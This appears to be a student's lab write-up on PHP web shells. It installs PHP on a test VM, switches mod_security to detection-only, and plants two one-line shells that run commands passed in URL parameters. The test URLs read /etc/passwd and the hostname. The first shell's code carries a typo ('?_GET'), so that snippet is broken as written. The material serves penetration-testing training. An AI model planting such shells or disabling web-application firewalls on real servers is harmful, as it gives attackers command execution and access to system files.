## PHP Shell Lab
Web shells are very common foothold for attackers and pen-testers alike.  Getting write access to a web server that supports PHP is all it takes to try and get a PHP shell loaded.

---
## Lab Prep - Install PHP
- On Rocky Web VM, to obtain a list of available PHP versions:
`dnf module list php` 
- Activate (enable) a newer module:
`dnf module enable php:8.2`
- Install PHP with modules usually installed with it:
`dnf install php php-cli php-gd php-curl php-zip php-mbstring`
- Validate installed version:
`php -v`
- Create the file /var/www/html/info.php with the following syntax:
~~~
<?php
    phpinfo();
?>
~~~
- Restart httpd
- On Kali -> http://your-web-server-ip/info.php
  - Displays default PHP config info

---
## Challenge 1
- Disable mod_security or the /etc/passwd file will not be readable.
~~~
sudo vi /etc/httpd/conf.d/mod_security.conf
~~~
## 
`SecRuleEngine on` > `SecRuleEngine DetectionOnly`

- Create a new web page for testing.
~~~
sudo vi /var/www/html/test.php
~~~
Add:
`<?php system(?_GET['name'])?>`

- Test URL:
~~~
http://10.0.17.110/test.php?name=cat%20/etc/passwd
~~~
<img width="834" height="271" alt="Screen Shot 2026-04-03 at 5 35 58 PM" src="https://github.com/user-attachments/assets/9085c7fd-eeb4-48c5-9edc-35102715265f" />

---
## Challenge 2
- Create a new web page for testing.
~~~
sudo vi /var/www/html/testing.php
~~~
Add:
`<?php $_GET[1]($_GET[2]); ?>`

- Test URL:
~~~
http://10.0.17.110/testing.php?1=system&2=hostname
~~~
<img width="630" height="208" alt="Screen Shot 2026-04-03 at 8 09 50 PM" src="https://github.com/user-attachments/assets/38de98f0-8415-46fc-b361-fd05019fb0a9" />
